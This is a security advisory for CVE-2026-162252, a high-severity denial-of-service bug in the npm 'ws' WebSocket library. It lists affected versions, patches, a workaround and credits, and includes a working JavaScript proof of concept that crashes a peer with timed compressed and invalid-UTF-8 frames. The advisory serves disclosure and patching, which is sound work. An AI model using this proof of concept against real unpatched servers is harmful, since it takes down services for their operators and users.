---
id: "ghsa-w7p6-25gg-jppr"
title: "GHSA-w7p6-25gg-jppr: ws: DoS via uncaught TypeError when parsing WebSocket frames"
aliases:
  - "GHSA-w7p6-25gg-jppr"
  - "CVE-2026-162252"
order: 79738769
ghsa:
  id: "GHSA-w7p6-25gg-jppr"
  severity: "HIGH"
  published: "2026-12-30T21:17:40Z"
  modified: "2026-12-30T21:17:42Z"
  ecosystems:
    - "npm"
  packages:
    - "ws"
  cwes:
    - "CWE-476"
---

# GHSA-w7p6-25gg-jppr: ws: DoS via uncaught TypeError when parsing WebSocket frames

| Field | Value |
| --- | --- |
| Advisory | GHSA-w7p6-25gg-jppr |
| Aliases | CVE-2026-162252 |
| GitHub severity | HIGH |
| CVSS_V3 | `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H` |
| Weaknesses | [CWE-476](https://cwe.mitre.org/data/definitions/476.html) |
| Published | 2026-12-30T21:17:40Z |
| Modified | 2026-12-30T21:17:42Z |
| Reviewed by GitHub | 2026-12-30T21:17:40Z |
| Published by NVD | 2026-12-29T22:19:38Z |
| GitHub reviewed | true |
| OSV schema | 1.4.0 |

## Affected packages

Ranges list OSV events: a version is affected from each "introduced" version up to (not including) the next "fixed" version, or through "last_affected".

| Ecosystem | Package | Affected ranges | Last known affected |
| --- | --- | --- | --- |
| npm | ws | introduced 5.0.0, fixed 5.2.9 |  |
| npm | ws | introduced 6.0.0, fixed 6.2.8 |  |
| npm | ws | introduced 7.0.0, fixed 7.5.15 |  |
| npm | ws | introduced 8.0.0, fixed 8.23.2 |  |

## Details

##### Impact

A peer can crash the other peer's process by sending properly timed frames that trigger a bug resulting in an uncaught `TypeError`.

##### Proof of concept

```js
import http from 'node:http';
import zlib from 'node:zlib';
import { Sender, WebSocketServer } from 'ws';

const wss = new WebSocketServer({
  perMessageDeflate: true,
  port: 0
});

wss.on('connection', function (ws) {
  ws.on('error', console.error);
});

wss.on('listening', function () {
  const request = http.request({
    port: wss.address().port,
    headers: {
      Connection: 'Upgrade',
      Upgrade: 'websocket',
      'Sec-WebSocket-Extensions': 'permessage-deflate',
      'Sec-WebSocket-Key': 'dGhlIHNhbXBsZSBub25jZQ==',
      'Sec-WebSocket-Version': 13
    }
  });

  request.on('error', console.error);

  request.on('upgrade', function (response, socket) {
    const data = Buffer.alloc(15 * 1024 * 1024, 'a');
    let payload = zlib.deflateRawSync(data, {
      finishFlush: zlib.constants.Z_SYNC_FLUSH
    });

    payload = payload.subarray(0, -4);

    const options = {
      fin: true,
      rsv1: false,
      opcode: 0x01,
      mask: true,
      readOnly: true
    };

    // A text frame with a compressed payload.
    const frame1 = Buffer.concat(
      Sender.frame(payload, { ...options, rsv1: true })
    );

    // A text frame with invalid UTF-8.
    const frame2 = Buffer.concat(Sender.frame(Buffer.from([0xf8]), options));

    socket.write(frame1);

    setTimeout(function () {
      socket.write(frame2);
    }, 15);

    setTimeout(function () {
      socket.write('a');
    }, 30);
  });

  request.end();
});
```

##### Workarounds

In vulnerable versions outside the 8.17.0 to 8.23.2 range, the issue can be prevented by disabling the `permessage-deflate` extension, which is already disabled by default on the server.

##### Patches

The vulnerability was fixed in ws@8.23.2 (https://github.com/websockets/ws/commit/3f52e49b796ea15af56bccfd0016e4c694477c19) and backported to ws@7.5.15 (https://github.com/websockets/ws/commit/8921bb52117ba14421562fb44834028cd2bc2d5c), ws@6.2.8 (https://github.com/websockets/ws/commit/a0085f72019cc0645edb55d787a57b170626ead4), and ws@5.2.9 (https://github.com/websockets/ws/commit/68827a9ff3419af6e4da7f6cdabd0f3adabfb462).

##### Credits

The vulnerability was responsibly disclosed by:

- [Dickson Wu](https://github.com/DicksonWu654)
- [Yidi Sprei](https://github.com/YidiDev)

## References

- WEB: <https://github.com/websockets/ws/security/advisories/GHSA-w7p6-25gg-jppr>
- ADVISORY: <https://nvd.nist.gov/vuln/detail/CVE-2026-162252>
- WEB: <https://github.com/websockets/ws/commit/3f52e49b796ea15af56bccfd0016e4c694477c19>
- WEB: <https://github.com/websockets/ws/commit/68827a9ff3419af6e4da7f6cdabd0f3adabfb462>
- WEB: <https://github.com/websockets/ws/commit/8921bb52117ba14421562fb44834028cd2bc2d5c>
- WEB: <https://github.com/websockets/ws/commit/a0085f72019cc0645edb55d787a57b170626ead4>
- PACKAGE: <https://github.com/websockets/ws>
- WEB: <https://github.com/websockets/ws/releases/tag/5.2.9>
- WEB: <https://github.com/websockets/ws/releases/tag/6.2.8>
- WEB: <https://github.com/websockets/ws/releases/tag/7.5.15>
- WEB: <https://github.com/websockets/ws/releases/tag/8.23.2>
